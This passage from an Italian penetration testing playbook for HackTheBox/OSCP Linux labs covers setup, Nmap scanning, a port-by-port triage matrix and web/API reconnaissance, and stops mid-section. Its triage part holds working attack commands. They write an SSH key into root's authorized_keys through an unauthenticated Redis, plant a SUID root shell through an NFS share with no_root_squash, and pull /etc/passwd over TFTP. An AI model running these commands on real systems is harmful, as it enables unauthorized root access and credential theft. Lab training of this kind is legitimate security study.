---
aliases:
  - Linux Master Playbook
  - Linux Oracle
  - HTB Linux Guide
tags:
  - htb
  - oscp
  - linux
  - methodology
  - runbook
  - cheatsheet
  - master
type: master-playbook
os: linux
version: 2.0
---
# 🐧 Linux Penetration Testing & HackTheBox — Oracolo Operativo

> [!abstract] 🗺️ Indice Operativo — Mappa della Kill Chain (Dall'IP a Root)
> | Fase | Sezione | Scopo Operativo | Azione Chiave & Target | Link Rapido |
> | :---: | :--- | :--- | :--- | :---: |
> | **`0`** | **Setup Iniziale & Workspace** | Preparazione ambiente | Variabili `$IP`/`$TUN0`, `/etc/hosts`, cartelle `{scans, files, exploits}` | [[#0. Setup Iniziale & Workspace\|⚡ Setup]] |
> | **`1`** | **Network Recon & Nmap** | Scansione delle porte | Pipeline TCP All-in-One 65.535 + Deep Scan, Scan Rapido, Scan UDP Top 20 | [[#1. Network Reconnaissance & Pipeline Nmap\|🔍 Recon]] |
> | **`2`** | **Service Triage (PentestPad)**| Matrice decisionale porte | Triage 28+ porte (FTP, SSH, NFS, Redis, MySQL, SNMP, LPD, Docker, etc.) | [[#2. Service Triage & Matrice Decisionale Porte (PentestPad)\|🎯 Triage]] |
> | **`3`** | **Web Recon & Foothold** | Ricognizione web & exploit | SSL SANs, Feroxbuster, FFUF vhost, .git, PCAP, SQLi, SSTI, CmdInj, CVE | [[#3. Web Recon, Content Discovery & Foothold\|🌐 Web]] |
> | **`4`** | **Shells, PTY & Persistenza** | Reverse shell & stabilità | Payload Base64 wrapped, PTY stabilization a 4 step, iniezione SSH key | [[#4. Reverse Shells, Stabilizzazione PTY & Persistenza\|🐚 Shells]] |
> | **`5`** | **File Transfer** | Caricamento strumenti | HTTP `/dev/shm`, socket `/dev/tcp` puro, Base64 chunked offline | [[#5. File Transfer (Attaccante ↔ Bersaglio)\|📦 Transfer]] |
> | **`6`** | **Movimento Laterale** | Da utente service a target | Credential hunting, dump DB locali, porte loopback 127.0.0.1, switch user | [[#6. Internal Reconnaissance & Movimento Laterale\|👤 Laterale]] |
> | **`7`** | **PrivEsc Sistematica** | Escalation a Root (7 Livelli) | Sudo, Capabilities, SUID + GTFOBins, Gruppi, .pth, Incron, Node 9229, LinPEAS | [[#7. Privilege Escalation Sistematica a Livelli\|👑 PrivEsc]] |
> | **`8`** | **Pivoting & Tunneling** | Esposizione servizi interni | Chisel reverse client/server, SOCKS5 proxy, SSH -L/-D/-R, Socat | [[#8. Pivoting & Port Forwarding\|🚇 Pivoting]] |
> | **`9`** | **Password Cracking** | Decifrazione credenziali | Hashcat (Shadow, DBs, best66), John (SSH keys, zip, pdf), script PBKDF2 | [[#9. Password Cracking & Post-Loot\|🔓 Cracking]] |
> | **`10`**| **Flags & Evidence** | Convalida e reportistica | Cattura `user.txt`/`root.txt`, verifica hash SHA256, logging evidenze | [[#10. Flags & Evidenze per il Report\|🚩 Flags]] |
---

## 🏷️ Definizione Variabili & Setup Shell

Prima di iniziare qualsiasi operazione, esporta le variabili d'ambiente nel terminale. Tutti i comandi del manuale sono progettati per funzionare immediatamente tramite copia-e-incolla.

| Variabile | Descrizione | Esempio |
| :--- | :--- | :--- |
| **`$IP`** | Indirizzo IP del bersaglio (sincronizzato automaticamente con `htb <IP>`) | `10.129.100.50` |
| **`$DOMAIN`** | Nome a dominio o vhost principale del bersaglio | `target.htb` |
| **`$TUN0`** | Tuo indirizzo IP sulla VPN di HackTheBox / Academy | `10.10.14.X` |
| **`$LPORT`** | Porta locale su cui mettersi in ascolto per la reverse shell | `4444` o `9001` |
| **`$PORT`** | Porta del servizio remoto specifico | `80`, `22`, `445`, `3306` |
| **`$USER`** | Username identificato durante la fase di enumerazione | `admin`, `www-data` |
| **`$PASS`** | Password o credenziale identificata | `Password123!` |

```bash
# 1. Imposta l'IP bersaglio (o usa il comando automatico: htb <IP>)
export IP="10.129.X.X"

# 2. Dominio bersaglio
export DOMAIN="target.htb"

# 3. Auto-detect IP VPN su interfaccia tun0
export TUN0=$(ip -4 addr show tun0 2>/dev/null | grep -oP '(?<=inet\s)\d+(\.\d+){3}')

# 4. Porta locale listener per reverse shell
export LPORT=4444
```

---

## 0. Setup Iniziale & Workspace

Crea una directory di lavoro pulita per la macchina bersaglio con la struttura minima necessaria e imposta la risoluzione dei nomi in `/etc/hosts`.

```bash
# 1. Creazione struttura cartelle standard (solo scans, files, exploits)
#> Workspace ordinato: output scansioni, file scaricati dal target, exploit da compilare
#- mkdir -p : crea le cartelle (e le intermedie) senza errore se già esistono
#- {scans,files,exploits} : espansione brace di bash — crea le tre cartelle in un colpo
mkdir -p {scans,files,exploits}

# 2. Aggiunta dell'IP e del dominio al file /etc/hosts
#> Indispensabile per i vhost: molte web app rispondono solo al nome, non all'IP nudo
#- echo "$IP $DOMAIN" : produce la riga host da aggiungere
#- sudo tee -a /etc/hosts : accoda (-a) la riga al file di sistema con i privilegi di root
echo "$IP $DOMAIN" | sudo tee -a /etc/hosts

# 3. Test rapido di reachability ICMP
#> Conferma che il target sia vivo e raggiungibile sulla VPN prima di perdere tempo a scansionare
#- ping -c 2 : invia solo 2 pacchetti ICMP e termina (count 2)
ping -c 2 $IP
```

---

## 1. Network Reconnaissance & Pipeline Nmap

Esegui la sequenza di scansione per mappare l'intera superficie di attacco senza perdere tempo. Tutti gli output vengono archiviati in `scans/`.

### 1.1 Pipeline TCP All-in-One (Discovery 65.535 Porte + Deep Scan Mirato)
Scansiona tutte le 65.535 porte a velocità massima, estrae con precisione le porte **aperte** e lancia subito il deep scan mirato (`-sC -sV`):
```bash
#- command nmap : ignora eventuali alias di nmap e usa il binario reale
#- -p- : scansiona tutte le 65.535 porte TCP (non solo le top 1000)
#- --min-rate 5000 : invia almeno 5000 pacchetti/sec (veloce; alzalo/abbassalo secondo la rete)
#- -Pn : salta l'host discovery, tratta l'host come attivo (utile se non risponde al ping)
#- awk -F'/' '/open/' : estrae solo i numeri di porta risultati 'open'
#- paste -sd, - : unisce le porte trovate in un'unica lista separata da virgole
#- -sC : esegue gli script NSE della categoria 'default' (enumerazione sicura)
#- -sV : rileva nome e versione dei servizi su ogni porta aperta
#- -p$ports : deep scan mirato solo sulle porte aperte trovate al passo 1
#- -oN scans/targeted.nmap : salva l'output in formato normale nel file indicato
ports=$(command nmap -p- --min-rate 5000 -Pn $IP | awk -F'/' '/^[0-9].*open/{print $1}' | paste -sd, -) && [ -n "$ports" ] && nmap -sC -sV -p$ports -Pn -oN scans/targeted.nmap $IP
```

### 1.2 Scan TCP Rapido (Top 1000 Porte)
Scansione rapida opzionale sulle porte più comuni per un primo riscontro immediato:
```bash
#- -sC : esegue gli script NSE di default (enumerazione sicura e informativa)
#- -sV : rileva nome e versione dei servizi su ogni porta aperta
#- -Pn : salta l'host discovery, tratta l'host come attivo
#- --min-rate 5000 : almeno 5000 pacchetti/sec per velocizzare la scansione
#- -oN scans/initial.nmap : salva l'output in formato normale nel file indicato
nmap -sC -sV -Pn --min-rate 5000 -oN scans/initial.nmap $IP
```

### 1.3 Scan UDP Mirato (Top 20 Porte Critiche)
Scansione UDP veloce e interattiva sui servizi chiave (SNMP, DNS, TFTP, NTP):
```bash
#- sudo : lo scan UDP (raw socket) richiede privilegi di root
#- -sU : esegue la scansione UDP (servizi come DNS, SNMP, TFTP, NTP)
#- --top-ports 20 : limita alle 20 porte UDP più comuni (lo scan UDP è lento)
#- -Pn : salta l'host discovery, tratta l'host come attivo
#- -oN scans/udp.nmap : salva l'output in formato normale nel file indicato
sudo nmap -sU --top-ports 20 -Pn -oN scans/udp.nmap $IP
```

---

## 2. Service Triage & Matrice Decisionale Porte (PentestPad)

> [!tip]- 🧭 Tabella Oracolo — Matrice Completa Porte & Servizi Linux (Clicca per espandere)
> | Porta / Protocollo | Primo Comando Copia-e-Incolla | Prossima Azione / Verifica Immediata |
> | :--- | :--- | :--- |
> | **21 FTP** | `nmap --script ftp-anon,ftp-syst -p 21 $IP` | Se anonimo → download ricorsivo; se scrivibile → test upload webshell in webroot |
> | **22 SSH** | `nc -vn $IP 22` · `ssh-audit $IP` | Banner grab, verifica algoritmi deboli, test credenziali scoperte |
> | **23 Telnet** | `telnet $IP 23` · `nc -vn $IP 23` | Traffico in chiaro, credenziali di default (`admin:admin`, `root:root`) |
> | **25/587 SMTP** | `nc -vn $IP 25` → `VRFY root` | Enumerazione utenti con VRFY/EXPN, test open relay, verifica software Postfix/Exim |
> | **53 DNS** | `dig axfr @$IP $DOMAIN` | Zone Transfer → se positivo aggiungi i sottodomini a `/etc/hosts` |
> | **69 UDP TFTP** | `tftp $IP -c get /etc/passwd` | Download non autenticato di file di sistema, configurazioni o chiavi |
> | **80/443 Web** | `whatweb http://$IP` | Fingerprint tecnologie, SSL SAN certs, fuzzing vhost e directory |
> | **88 Kerberos** | `kerbrute userenum -d $DOMAIN --dc $IP /usr/share/seclists/Usernames/top-usernames-shortlist.txt` | Enumerazione utenti senza autenticazione |
> | **110 POP3 / 143 IMAP** | `nc -vn $IP 110` · `curl -k "imaps://$IP" -u $USER:$PASS` | Sniffing traffico in chiaro, download email ed estrazione credenziali/allegati |
> | **111 RPC / 2049 NFS** | `showmount -e $IP` · `mount -t nfs -o nolock $IP:/share /mnt/nfs` | Ricerca file sensibili, backup, PDF di onboarding o cartelle `.ssh/` |
> | **139/445 Samba** | `netexec smb $IP -u '' -p '' --shares` · `smbclient -L //$IP -N` | Test null/guest session, download ricorsivo share in `files/` |
> | **161 UDP SNMP** | `onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt $IP` | `snmpwalk -v2c -c <comm> $IP` → processi, interfacce, utenti e comandi eseguiti |
> | **389/636 LDAP** | `ldapsearch -x -H ldap://$IP -b "" -s base namingcontexts` | Dump dell'albero LDAP anonimo o con credenziali |
> | **515 LPD Printer** | `nc -vn $IP 515` · Test RFC 1179 injection | Command injection tramite parametri malformati del demone di stampa |
> | **873 rsync** | `rsync --list-only rsync://$IP/` | Download/upload file non autenticato, scrittura chiave in `~/.ssh/authorized_keys` |
> | **1433 MSSQL** | `impacket-mssqlclient $USER:$PASS@$IP` | Query schema, esecuzione comandi con `xp_cmdshell`, linked servers |
> | **2375/2376 Docker** | `curl -s http://$IP:2375/version` · `docker -H tcp://$IP:2375 ps` | Docker daemon esposto non autenticato → escape immediato montando `/` dell'host |
> | **3306 MySQL** | `mysql -h $IP -u root --password=""` · `nxc mysql $IP -u '' -p ''` | Test root senza password, dump database, `information_schema` |
> | **4369 EPMD / 5672 Rabbit** | `erl -sname test -setcookie <COOKIE>` | Erlang port mapper → estrazione cluster cookie per RCE |
> | **5000 Docker Reg / Flask**| `curl -s http://$IP:5000/v2/_catalog` | Catalogo Docker Registry privato → download layer e ispezione file sorgente |
> | **5432 PostgreSQL** | `psql -h $IP -U postgres -W` | Dump tabelle, esecuzione comandi via `COPY ... FROM PROGRAM` |
> | **5985/5986 WinRM** | `evil-winrm -i $IP -u $USER -p $PASS` | Shell remota interattiva con credenziali o Pass-The-Hash |
> | **6379 Redis** | `redis-cli -h $IP ping` · `redis-cli -h $IP info` | Test no-auth → scrittura chiave SSH in `/root/.ssh/authorized_keys` o cronjob |
> | **6443 K8s API** | `curl -sk https://$IP:6443/version` | Kubernetes/K3s API Server → test permessi anonimi o token ServiceAccount |
> | **8086 InfluxDB** | `curl -i -XPOST "http://$IP:8086/query" --data-urlencode "q=SHOW DATABASES"` | REST API senza auth → dump misurazioni e credenziali |
> | **10250 Kubelet** | `curl -sk https://$IP:10250/pods` | Kubelet API → dump pod o command execution se `--anonymous-auth` attivo |
> | **9000 PHP-FPM / Portainer**| `cgi-fcgi -bind -connect $IP:9000` | FastCGI exploitation per RCE arbitrario su PHP |
> | **9200/9300 Elastic** | `curl -s http://$IP:9200/_cat/indices?v` · `curl -s http://$IP:9200/_search?q=*` | Dump di indici, credenziali e log memorizzati |
> | **9229 Node Inspector**| Connessione Chrome DevTools (`chrome://inspect`) | Remote Debugging protocol → esecuzione codice JS come processo owner |
> | **11211 Memcached** | `echo "stats items" \| nc -vn $IP 11211` | Dump chiavi e sessioni memorizzate in cache RAM |
> | **27017 MongoDB** | `mongosh "mongodb://$IP:27017"` | Connessione no-auth → `show dbs`, `use <db>`, `db.<coll>.find()` |
> | **50000 Jenkins** | `http://$IP:50000/` o `http://$IP:8080/script` | Groovy Script Console → RCE istantaneo |

---

### 2.1 Comandi di Triage Immediato per Servizi Chiave

```bash
# --- NFS (Porta 2049 / 111) ---
# Mostra le share esportate
#> Primo check NFS: elenca cosa è condiviso e con che percorso, prima di montare qualcosa
#- showmount : interroga il servizio mountd di NFS
#- -e : mostra la lista delle share esportate ('export list') dell'host
showmount -e $IP

# Monta la share localmente in /mnt/nfs
#> Monti lo share come se fosse una cartella locale: sfoglialo cercando chiavi SSH, backup e file sensibili
#- mount -t nfs : monta un filesystem di tipo NFS
#- -o nolock : disabilita il file locking (evita blocchi quando lockd non è raggiungibile)
#- -o vers=3 : forza NFS versione 3 (spesso senza autenticazione utente)
#- $IP:/share : host remoto e percorso della share da montare
#- /mnt/nfs : punto di mount locale dove sfogliare i file
sudo mkdir -p /mnt/nfs && sudo mount -t nfs -o nolock,vers=3 $IP:/share /mnt/nfs

# Se in /etc/exports è presente no_root_squash, montando la share come root da Kali:
#> Con no_root_squash il tuo root locale resta root sulla share: crei un bash SUID che ti dà root sul target
# cp /bin/bash /mnt/nfs/rootbash && chmod +s /mnt/nfs/rootbash
# Poi sul target esegui: /share/rootbash -p (per ottenere root shell)
```

```bash
# --- SMB / Samba (Porta 445 / 139) ---
# Lista share con login anonimo
#> Primo test SMB: scopri quali share esistono senza alcuna credenziale
#- smbclient : client SMB/CIFS della suite Samba
#- -L //$IP : elenca ('list') le share condivise dall'host
#- -N : nessuna password (tentativo di sessione nulla/anonima)
smbclient -L //$IP -N

# Connessione interattiva anonima
#> Entra nello share in modalità interattiva per sfogliarlo manualmente file per file
#- //$IP/share : host e nome della share a cui connettersi
#- -N : sessione anonima senza password
smbclient //$IP/share -N

# Download ricorsivo di tutti i file della share in files/
#> Scarica tutto in blocco invece di navigare a mano: più veloce per poi cercare credenziali offline
#- -N : sessione anonima senza password
#- -c "..." : esegue i comandi indicati senza entrare in modalità interattiva
#- prompt OFF : disattiva la conferma per ogni file (download non interattivo)
#- recurse ON : scende ricorsivamente in tutte le sottocartelle
#- mget * : scarica ('get') tutti i file corrispondenti
smbclient //$IP/share -N -c "prompt OFF; recurse ON; mget *"
```

```bash
# --- SNMP (Porta 161 UDP) ---
# Identifica la community string valida
#> La community è come una password SNMP: senza quella (spesso 'public') non puoi interrogare nulla
#- onesixtyone : brute-forcer veloce di community string SNMP
#- -c <file> : wordlist di community string da provare
#- $IP : host SNMP bersaglio
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt $IP

# Dump lista processi in esecuzione
#> Gli argomenti dei processi mostrati qui nascondono spesso credenziali passate in chiaro sulla riga di comando
#- snmpwalk : interroga ricorsivamente un sottoalbero di OID SNMP
#- -v2c : usa SNMP versione 2c
#- -c public : community string (qui 'public', la più comune)
#- 1.3.6.1.2.1.25.4.2.1.2 : OID della tabella dei processi in esecuzione (HOST-RESOURCES-MIB)
snmpwalk -v2c -c public $IP 1.3.6.1.2.1.25.4.2.1.2

# Dump comandi personalizzati eseguiti da SNMP
#> Alcuni demoni espongono via SNMP l'output di comandi custom configurati dall'amministratore: vale la pena controllare
#- -v2c : usa SNMP versione 2c
#- -c public : community string
#- 1.3.6.1.4.1.2021.50 : OID dei comandi 'extend' personalizzati (UCD-SNMP-MIB)
snmpwalk -v2c -c public $IP 1.3.6.1.4.1.2021.50
```

```bash
# --- Redis (Porta 6379) ---
# Test rapido di connessione senza credenziali
#> Redis spesso non ha autenticazione: un PONG qui conferma accesso completo e immediato al servizio
#- redis-cli : client a riga di comando di Redis
#- -h $IP : host Redis a cui connettersi
#- ping : comando di test; risponde 'PONG' se il server è raggiungibile e aperto
redis-cli -h $IP ping

# Informazioni su versione del demone e database
#> La versione esatta serve a cercare CVE specifiche note per quella build di Redis
#- -h $IP : host Redis
#- info : stampa versione, configurazione e statistiche del server
redis-cli -h $IP info

# Lista tutte le chiavi memorizzate
#> I dati salvati in Redis (sessioni, cache, config) possono contenere credenziali riusabili
#- -h $IP : host Redis
#- keys '*' : elenca tutte le chiavi presenti (pattern '*' = qualsiasi)
redis-cli -h $IP keys '*'

# Scrittura chiave SSH pubblica su Redis non protetto
#> Redis senza auth può scrivere file arbitrari: forzi il salvataggio di un valore come authorized_keys di root → SSH diretto come root
#- -x set crackit : crea la chiave 'crackit' leggendone il valore da stdin (-x)
#- config set dir /root/.ssh/ : sposta la cartella di salvataggio del DB in .ssh di root
#- config set dbfilename authorized_keys : rinomina il file del DB in authorized_keys
#- save : scrive su disco, materializzando la tua chiave pubblica come authorized_keys
(echo -e "\n\n"; cat ~/.ssh/htb.pub; echo -e "\n\n") > /tmp/ssh.txt
redis-cli -h $IP -x set crackit < /tmp/ssh.txt
redis-cli -h $IP config set dir /root/.ssh/
redis-cli -h $IP config set dbfilename "authorized_keys"
redis-cli -h $IP save
```

```bash
# --- MySQL / MariaDB (Porta 3306) ---
# Test login root senza password
#> Molte installazioni di sviluppo lasciano root senza password: il primo test da provare sempre
#- mysql : client a riga di comando di MySQL/MariaDB
#- -h $IP : host del database
#- -u root : utente con cui autenticarsi
#- --password="" : password vuota (test dell'account root senza password)
#- -e "..." : esegue la query indicata e termina (non entra in modalità interattiva)
mysql -h $IP -u root --password="" -e "SHOW DATABASES;"

# Query ricognizione universale schema di tabelle e colonne
#> Mappa tutte le tabelle/colonne di ogni database applicativo in una sola query: individua subito dove cercare credenziali
#- -h $IP : host del database
#- -u $USER : utente
#- -p$PASS : password attaccata al flag (senza spazio, come richiede mysql)
#- -e "SELECT ... information_schema.columns" : interroga il catalogo per listare tabelle/colonne
mysql -h $IP -u $USER -p$PASS -e "SELECT table_schema, table_name, column_name FROM information_schema.columns WHERE table_schema NOT IN ('information_schema','mysql','performance_schema','sys');"

# Se il client mysql non è installato sulla tua macchina: one-liner Python3 con pymysql
#> pymysql è spesso già presente (dipendenza comune di app web Python): niente bisogno di apt install mysql-client
#- python3 -c "..." : esegue lo script Python inline
#- pymysql.connect(host,user,password) : apre la connessione al database
#- cur.execute / fetchall : lancia la query e stampa tutte le righe risultanti
python3 -c "import pymysql,sys; c=pymysql.connect(host='$IP',user='root',password=''); cur=c.cursor(); cur.execute('SHOW DATABASES;'); [print(r) for r in cur.fetchall()]"
```

```bash
# --- MySQL / MariaDB: Enumerazione Manuale (dentro il prompt mysql>) ---
# 1. Lista tutti i database visibili dall'utente connesso:
#> Primo comando sempre: ti mostra quali database esistono e dove andare a cercare
SHOW DATABASES;

# 2. Seleziona il database di interesse (es. quello dell'applicazione web):
#> Entri "dentro" il database scelto: da qui in poi le query puntano alle sue tabelle
USE nome_database;

# 3. Lista tutte le tabelle del database selezionato:
#> Mappa le tabelle presenti: cerca nomi tipo users, accounts, credentials, config
SHOW TABLES;

# 4. Dump completo di una tabella specifica (es. utenti/credenziali):
#> Estrai tutte le righe: qui trovi tipicamente hash di password, username, API key
SELECT * FROM nome_tabella;

# 5. Controlla i privilegi dell'utente corrente (FILE/SUPER possono portare a RCE):
#> Se hai FILE puoi leggere/scrivere file sul filesystem (es. webshell in /var/www); SUPER apre ad abusi più ampi
SHOW GRANTS FOR CURRENT_USER;
```

---

## 3. Web Recon, Content Discovery & Foothold

> [!important] 🌐 Manuale Completo Web Exploitation (Oracolo Dedicato)
> La guida esaustiva e dettagliata a tutti i vettori di attacco web (**SQLi, Command Injection, SSTI, File Upload, LFI/RFI, SSRF, CSRF, XSS Bot Exploitation, XXE, Insecure Deserialization, JWT Bypasses, Prototype Pollution, GraphQL & MCP**) è centralizzata nel manuale dedicato:
> 🔗 **🌐 Web Application Penetration Testing — Oracolo Operativo (sezione 11)**

Il flusso sequenziale per la ricognizione rapida del servizio web sul bersaglio:

### 3.1 Fingerprinting Tecnologico & Certificati SSL
I certificati SSL spesso rivelano sottodomini o virtual host interni (`staging.target.htb`, `mail.target.htb`):
```bash
# 1. Fingerprint rapido tecnologie web
#> Identifica CMS, framework e versioni in un colpo solo: orienta subito la ricerca di exploit mirati
#- whatweb : identifica le tecnologie web di un sito
#- -a 3 : livello di aggressività 3 (scansione approfondita, non solo la home)
#- | tee scans/whatweb.txt : mostra a schermo E salva l'output nel file
whatweb -a 3 https://$DOMAIN | tee scans/whatweb.txt

# 2. Header HTTP e Server Banner
#> Gli header rivelano spesso la versione esatta del server/framework, utile per cercare CVE puntuali
#- curl : client HTTP a riga di comando
#- -s : modalità silenziosa (niente barra di progresso)
#- -I : richiede solo gli header HTTP (metodo HEAD)
#- -k : accetta certificati TLS non validi/self-signed
curl -sI -k https://$DOMAIN

# 3. Estrazione SAN (Subject Alternative Names) e CN dal certificato SSL
#> Il certificato elenca spesso vhost/sottodomini interni (staging, mail, api) non altrimenti visibili
#- openssl s_client -connect $IP:443 : apre una connessione TLS verso host:porta
#- -servername $DOMAIN : invia l'SNI (necessario per i certificati basati su vhost)
#- openssl x509 -noout -text : decodifica il certificato in formato leggibile
#- grep -A 2 "Subject Alternative Name" : mostra la riga dei SAN e le 2 successive
openssl s_client -connect $IP:443 -servername $DOMAIN </dev/null 2>/dev/null | openssl x509 -noout -text | grep -A 2 "Subject Alternative Name"

# 4. Regex Scraping per Email, Sottodomini ed Endpoint API da bundle JS / HTML
#> I bundle JS lato client contengono spesso endpoint API e indirizzi email non linkati altrove nel sito
#- curl -s -k : scarica in silenzio il bundle ignorando il certificato TLS
#- grep -oP : stampa solo (-o) le parti che combaciano usando regex Perl (-P)
#- (?<=/api/) : lookbehind — cattura ciò che segue "/api/" senza includerlo
#- sort -u : ordina ed elimina i duplicati
curl -sk https://$DOMAIN/static/js/main.js | grep -oP '(?<=/api/)[a-zA-Z0-9_/.-]+' | sort -u
curl -sk https://$DOMAIN/ | grep -oP '(?<=\\@)[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}' | sort -u
```

### 3.2 Directory & File Busting (Feroxbuster & Gobuster)
```bash
# --- FEROXBUSTER (Scelta Primaria - Veloce, Ricorsivo, Auto-Redirect) ---
#> Scova cartelle e file nascosti ricorsivamente; -x prova estensioni comuni (.bak/.env spesso nascondono segreti)
#- -u http://$DOMAIN : URL di base da cui partire
#- --redirects : segue i redirect HTTP (30x) invece di fermarsi
#- -w <wordlist> : lista di parole (path candidati) da provare
#- -x php,html,txt,json,js,bak,env : prova anche queste estensioni per ogni parola
#- -k : ignora errori di certificato TLS
#- -t 50 : 50 thread concorrenti (velocità)
#- --depth 2 : profondità massima di ricorsione nelle cartelle trovate
#- -o scans/ferox_dirs.txt : salva i risultati nel file
feroxbuster -u http://$DOMAIN --redirects \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt \
  -x php,html,txt,json,js,bak,env -k -t 50 --depth 2 -o scans/ferox_dirs.txt

#- -u http://$DOMAIN:8443 : come sopra ma su un'altra porta web (8443)
#- -w api-endpoints.txt : wordlist specifica per endpoint API
#- -x .../-k/-t/--depth/-o : stessi flag del comando feroxbuster precedente
feroxbuster -u http://$DOMAIN:8443 --redirects \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -x php,html,txt,json,js,bak,env -k -t 50 --depth 2 -o scans/ferox_dirs.txt

# --- GOBUSTER (Alternativa Classica) ---
#> Stesso obiettivo di feroxbuster: usalo come seconda opinione se un server blocca o rallenta l'altro tool
#- dir : modalità directory/file brute-forcing
#- -u http://$DOMAIN : URL di base
#- -k : ignora errori di certificato TLS
#- -r : segue i redirect HTTP
#- -w <wordlist> : lista di path candidati
#- -x php,html,txt,json,js,bak,env : estensioni da provare per ogni parola
#- -b 404 : considera 'negativo' lo status 404 (blacklist); mostra gli altri
#- -t 40 : 40 thread concorrenti
#- -o scans/gobuster_dirs.txt : salva i risultati nel file
gobuster dir -u http://$DOMAIN -k -r \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt \
  -x php,html,txt,json,js,bak,env -b 404 -t 40 -o scans/gobuster_dirs.txt
```

### 3.3 Virtual Host & Subdomain Fuzzing (FFUF)
Fondamentale su HackTheBox: un'applicazione web complessa si trova quasi sempre su un virtual host nascosto:
```bash
# 1. Fuzzing VHost rapido (Top 5.000) con autocalibrazione (-ac)
#> Su HTB l'app vera si trova spesso su un vhost nascosto (dev./staging.): -ac filtra le risposte false positive identiche
#- ffuf : fuzzer web veloce; FUZZ è il segnaposto sostituito da ogni parola
#- -u http://$DOMAIN : URL bersaglio (l'Host header cambia, non l'URL)
#- -H "Host: FUZZ.$DOMAIN" : inietta la parola nell'header Host (fuzzing vhost)
#- -w <wordlist> : lista di sottodomini candidati
#- -k : ignora errori di certificato TLS
#- -ac : autocalibrazione, filtra automaticamente le risposte 'rumore' ripetute
#- -c : output colorato
#- -o scans/vhosts.json : salva i risultati in JSON
ffuf -u http://$DOMAIN -H "Host: FUZZ.$DOMAIN" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt \
  -k -ac -c -o scans/vhosts.json

# 2. Visualizza i risultati salvati nel file JSON
#> Estrae dal JSON solo status e dimensione: individua subito il vhost con risposta diversa dal default
#- jq : processore di JSON a riga di comando
#- -r : output raw (stringhe senza virgolette)
#- '.results[] | ...' : per ogni risultato stampa status, nome vhost e dimensione
jq -r '.results[] | "[\(.status)] \(.input.FUZZ).'$DOMAIN' (Size: \(.length))"' scans/vhosts.json 2>/dev/null

# 3. Fuzzing VHost approfondito (Top 20.000 / 110.000) se il rapido non trova nulla
#> Se la wordlist corta non trova nulla, allarga la ricerca prima di arrenderti
#- -u https://$DOMAIN : come il fuzzing rapido ma in HTTPS
#- -w subdomains-top1million-20000.txt : wordlist più ampia (20k sottodomini)
#- -H/-k/-ac/-c/-o : stessi flag del fuzzing vhost rapido
ffuf -u https://$DOMAIN -H "Host: FUZZ.$DOMAIN" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -k -ac -c -o scans/vhosts_deep.json

# 4. Se trovi un VHost (es. dev.target.htb), aggiungilo subito a /etc/hosts:
#> Il vhost va risolto localmente prima di poterlo visitare dal browser o colpire con altri tool
#- echo "$IP dev.$DOMAIN ..." : riga 'IP nomi' da aggiungere a /etc/hosts
#- | sudo tee -a /etc/hosts : scrive in append (-a) nel file di sistema via sudo
echo "$IP dev.$DOMAIN api.$DOMAIN staging.$DOMAIN" | sudo tee -a /etc/hosts
```

### 3.4 API Recon, Kiterunner & Documentazione Automatica (Swagger / OpenAPI / GraphQL)

Spesso le API espongono definizioni o documentazione autogenerata e schemi di routing dedicati:

* **Endpoint comuni di documentazione da verificare:**
  * `/swagger.json` o `/api/swagger.json`
  * `/openapi.json` o `/api/v1/openapi.json`
  * `/swagger-ui/` o `/swagger-ui.html`
  * `/api-docs` o `/v2/api-docs`
  * `/docs`
  * `/graphql` o `/graphiql`

```bash
# 1. Verifica rapida specifiche OpenAPI / Swagger esposte
#> Se lo schema API è esposto, ottieni la mappa completa degli endpoint senza fare alcun fuzzing
#- curl -s : modalità silenziosa (niente barra di progresso)
#- -k : non verifica il certificato TLS (utile con certificati self-signed)
#- jq -r '.paths | keys[]' : estrae in testo grezzo l'elenco dei path definiti nello schema
#- 2>/dev/null : scarta gli errori se la risposta non è JSON valido
curl -sk https://$DOMAIN/openapi.json | jq -r '.paths | keys[]' 2>/dev/null
curl -sk https://$DOMAIN/swagger.json | jq -r '.paths | keys[]' 2>/dev/null

# 2. Fuzzing documentazione API con SecLists
#> Se lo schema non è alla URL standard, cerca dove è esposta la documentazione
#- -u .../FUZZ : la parola FUZZ viene sostituita da ogni voce della wordlist
#- -w <file> : wordlist di path di documentazione API
#- -mc 200,301,302 : mostra solo le risposte con questi codici di stato (match codes)
ffuf -u https://$DOMAIN/FUZZ -w /usr/share/seclists/Discovery/Web-Content/swagger.txt -mc 200,301,302

# 3. KITERUNNER — Scansione API rapida (routes-small.kite)
#> Kiterunner conosce migliaia di rotte API reali (non solo parole): trova endpoint che un wordlist generico perde
# NOTA: Le rotte nel file .kite contengono già il prefisso /api/; puntare alla root del vhost
#- kr scan <url> : scansiona l'host usando il dataset di rotte compilate
#- -w ...routes-small.kite : dataset compatto di rotte API
#- --fail-status-codes 404 : considera i 404 come "non trovato" (li scarta dall'output)
#- -x 5 : 5 richieste parallele per target (concorrenza)
kr scan https://$DOMAIN -w ~/Tools/kiterunner/routes-small.kite --fail-status-codes 404 -x 5

# 4. KITERUNNER — Scansione approfondita forzata (routes-large.kite)
#> Se la wordlist piccola non trova nulla, passa al dataset esteso prima di arrenderti sull'API
#- -w ...routes-large.kite : dataset esteso di rotte API
#- --kitebuilder-full-scan : prova tutte le combinazioni metodo/rotta del dataset (più lento ma completo)
#- --fail-status-codes 404 : scarta i 404
#- -x 5 : 5 richieste parallele
kr scan https://$DOMAIN -w ~/Tools/kiterunner/routes-large.kite --kitebuilder-full-scan --fail-status-codes 404 -x 5

# 5. KITERUNNER — Bruteforce con wordlist testuale (SecLists)
#> Variante con wordlist testuale classica quando preferisci parole invece delle rotte precompilate
#- kr brute <url> : bruteforce di endpoint usando una wordlist testuale
#- -w <file> : wordlist di endpoint API
#- -x 5 : 5 richieste parallele
kr brute https://$DOMAIN/api -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -x 5

# 6. Crawling automatico endpoint & rotte JS con Katana
#> Segue i link e analizza il JS lato client (-jc) per scoprire endpoint che un crawler semplice non vede
#- -u <url> : URL di partenza del crawl
#- -jc : abilita il parsing del JavaScript (JS crawling) per estrarre endpoint nascosti
